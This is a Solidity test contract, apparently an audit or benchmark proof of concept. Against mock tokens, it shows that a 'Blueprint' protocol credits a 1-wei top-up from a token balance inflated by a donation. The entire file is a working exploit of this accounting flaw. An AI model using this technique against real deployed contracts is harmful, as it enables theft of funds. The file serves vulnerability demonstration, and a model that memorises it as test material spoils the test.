// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _measureToken(address(mockToken));

        // Owner configures payment token and create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker holds tokens and approves the protocol.
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Inflate the Blueprint contract's token balance (donation).
        mockToken.mint(address(blueprint), 1_000_000e18);

        // Attacker performs a dust top-up.
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        uint256 credited = blueprint.userTopUpMp(attacker, address(mockToken));
        // Claim: credit is computed from inflated balance, not the transferred amount.
        assertGt(credited, 1e18, "dust top-up did not credit inflated amount");
    }
}
